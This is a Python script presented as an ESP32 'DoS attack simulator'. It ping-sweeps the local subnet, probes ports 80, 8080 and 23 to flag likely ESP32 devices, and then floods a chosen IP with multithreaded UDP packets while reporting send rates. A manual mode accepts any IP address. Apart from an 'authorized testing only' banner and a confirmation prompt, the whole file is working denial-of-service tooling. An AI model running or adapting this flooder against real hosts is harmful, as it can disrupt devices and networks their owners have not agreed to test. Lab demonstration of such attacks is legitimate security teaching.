import socket
import threading
import time
import subprocess
import platform
from concurrent.futures import ThreadPoolExecutor
import netifaces

class NetworkAttacker:
    def __init__(self):
        self.esp32_ip = None
        self.attack_active = False
        self.packets_sent = 0
        
    def discover_esp32(self):
        """Automatically discover ESP32 on the network"""
        print("🔍 Scanning network for ESP32 devices...")
        
        # Get network gateway and subnet
        gateway = netifaces.gateways()['default'][netifaces.AF_INET][0]
        network_prefix = '.'.join(gateway.split('.')[:-1]) + '.'
        
        print(f"📡 Scanning network: {network_prefix}1-255")
        
        esp32_candidates = []
        
        def ping_host(ip):
            try:
                # Ping with short timeout
                param = "-n 1" if platform.system().lower() == "windows" else "-c 1"
                command = ["ping", param, "-W" if platform.system().lower() == "windows" else "-w", "1000", ip]
                result = subprocess.run(command, capture_output=True, text=True)
                
                if result.returncode == 0:
                    # Try to identify ESP32 by checking common ports
                    if self.is_esp32_device(ip):
                        esp32_candidates.append(ip)
                        print(f"✅ Found potential ESP32: {ip}")
                    else:
                        print(f"📱 Found device: {ip}")
            except:
                pass
        
        # Scan all IPs in the subnet
        with ThreadPoolExecutor(max_workers=50) as executor:
            for i in range(1, 255):
                ip = f"{network_prefix}{i}"
                executor.submit(ping_host, ip)
        
        return esp32_candidates
    
    def is_esp32_device(self, ip):
        """Check if device is likely an ESP32"""
        try:
            # Check common ESP32 ports
            ports_to_check = [80, 8080, 23]  # HTTP, alternative HTTP, Telnet
            
            for port in ports_to_check:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                result = sock.connect_ex((ip, port))
                sock.close()
                
                if result == 0:
                    print(f"🎯 Port {port} open on {ip} - likely ESP32")
                    return True
        except:
            pass
        
        return False
    
    def udp_flood_attack(self, target_ip, duration=30, num_threads=15):
        """Perform UDP flood attack on target IP"""
        print(f"🚀 Starting UDP Flood Attack on {target_ip}")
        print(f"⏰ Duration: {duration} seconds")
        print(f"🧵 Threads: {num_threads}")
        print("=" * 50)
        
        self.attack_active = True
        self.packets_sent = 0
        start_time = time.time()
        
        def flood_thread(thread_id):
            thread_packets = 0
            while self.attack_active and (time.time() - start_time) < duration:
                try:
                    # Create UDP socket
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    
                    # Send random data to random ports
                    payload = b'X' * 512  # 512 bytes of data
                    random_port = (thread_id * 1000) + (thread_packets % 1000)
                    
                    sock.sendto(payload, (target_ip, random_port))
                    sock.close()
                    
                    thread_packets += 1
                    self.packets_sent += 1
                    
                except Exception as e:
                    pass
        
        # Start attack threads
        threads = []
        for i in range(num_threads):
            thread = threading.Thread(target=flood_thread, args=(i,))
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # Monitor attack progress
        try:
            last_display = 0
            while time.time() - start_time < duration and self.attack_active:
                current_time = time.time()
                if current_time - last_display >= 1:
                    elapsed = current_time - start_time
                    rate = self.packets_sent / elapsed if elapsed > 0 else 0
                    print(f"📊 Rate: {rate:,.0f} pkt/s | Total: {self.packets_sent:,} packets")
                    last_display = current_time
                time.sleep(0.1)
                
        except KeyboardInterrupt:
            print("\n🛑 Attack interrupted by user")
        
        # Cleanup
        self.attack_active = False
        time.sleep(1)
        
        total_duration = time.time() - start_time
        avg_rate = self.packets_sent / total_duration
        
        print("=" * 50)
        print(f"✅ Attack completed!")
        print(f"📨 Total packets sent: {self.packets_sent:,}")
        print(f"⚡ Average rate: {avg_rate:,.0f} packets/sec")
        print(f"🕒 Duration: {total_duration:.1f} seconds")
    
    def run_auto_attack(self, duration=30):
        """Automatically discover and attack ESP32"""
        print("🤖 Starting Auto-Discovery + Attack Mode")
        print("⚠️  Make sure ESP32 is connected to the same WiFi hotspot!")
        
        # Step 1: Discover ESP32
        esp32_devices = self.discover_esp32()
        
        if not esp32_devices:
            print("❌ No ESP32 devices found on the network!")
            print("💡 Make sure:")
            print("   - ESP32 is connected to the same WiFi")
            print("   - WiFi hotspot is active")
            print("   - ESP32 is powered on and running")
            return
        
        # Step 2: Select target
        if len(esp32_devices) == 1:
            target_ip = esp32_devices[0]
            print(f"🎯 Auto-selected ESP32: {target_ip}")
        else:
            print("\n🔢 Multiple ESP32 devices found:")
            for i, ip in enumerate(esp32_devices, 1):
                print(f"   {i}. {ip}")
            
            try:
                choice = int(input("📝 Select device (number): ")) - 1
                target_ip = esp32_devices[choice]
            except:
                print("❌ Invalid selection, using first device")
                target_ip = esp32_devices[0]
        
        # Step 3: Confirm and attack
        print(f"\n🎯 Target: {target_ip}")
        confirm = input("🚀 Start DoS attack? (y/N): ").lower().strip()
        
        if confirm == 'y':
            self.udp_flood_attack(target_ip, duration)
        else:
            print("❌ Attack cancelled")

def main():
    print("=" * 60)
    print("🔒 IoT Cybersecurity Demo - ESP32 DoS Attack Simulator")
    print("=" * 60)
    print("⚠️  FOR EDUCATIONAL AND AUTHORIZED TESTING ONLY!")
    print("⚠️  Only use on your own devices and networks!")
    print()
    
    attacker = NetworkAttacker()
    
    while True:
        print("\n🎮 Choose attack mode:")
        print("1. 🤖 Auto-discover + Attack (Recommended)")
        print("2. 🎯 Manual IP Attack")
        print("3. ❌ Exit")
        
        choice = input("\nSelect option (1-3): ").strip()
        
        if choice == '1':
            try:
                duration = int(input("Attack duration (seconds) [30]: ") or "30")
                attacker.run_auto_attack(duration)
            except ValueError:
                print("❌ Invalid duration, using 30 seconds")
                attacker.run_auto_attack(30)
                
        elif choice == '2':
            target_ip = input("Enter ESP32 IP address: ").strip()
            if target_ip:
                try:
                    duration = int(input("Attack duration (seconds) [30]: ") or "30")
                    attacker.udp_flood_attack(target_ip, duration)
                except ValueError:
                    print("❌ Invalid duration, using 30 seconds")
                    attacker.udp_flood_attack(target_ip, 30)
            else:
                print("❌ No IP address provided")
                
        elif choice == '3':
            print("👋 Exiting...")
            break
        else:
            print("❌ Invalid option")

if __name__ == "__main__":
    main()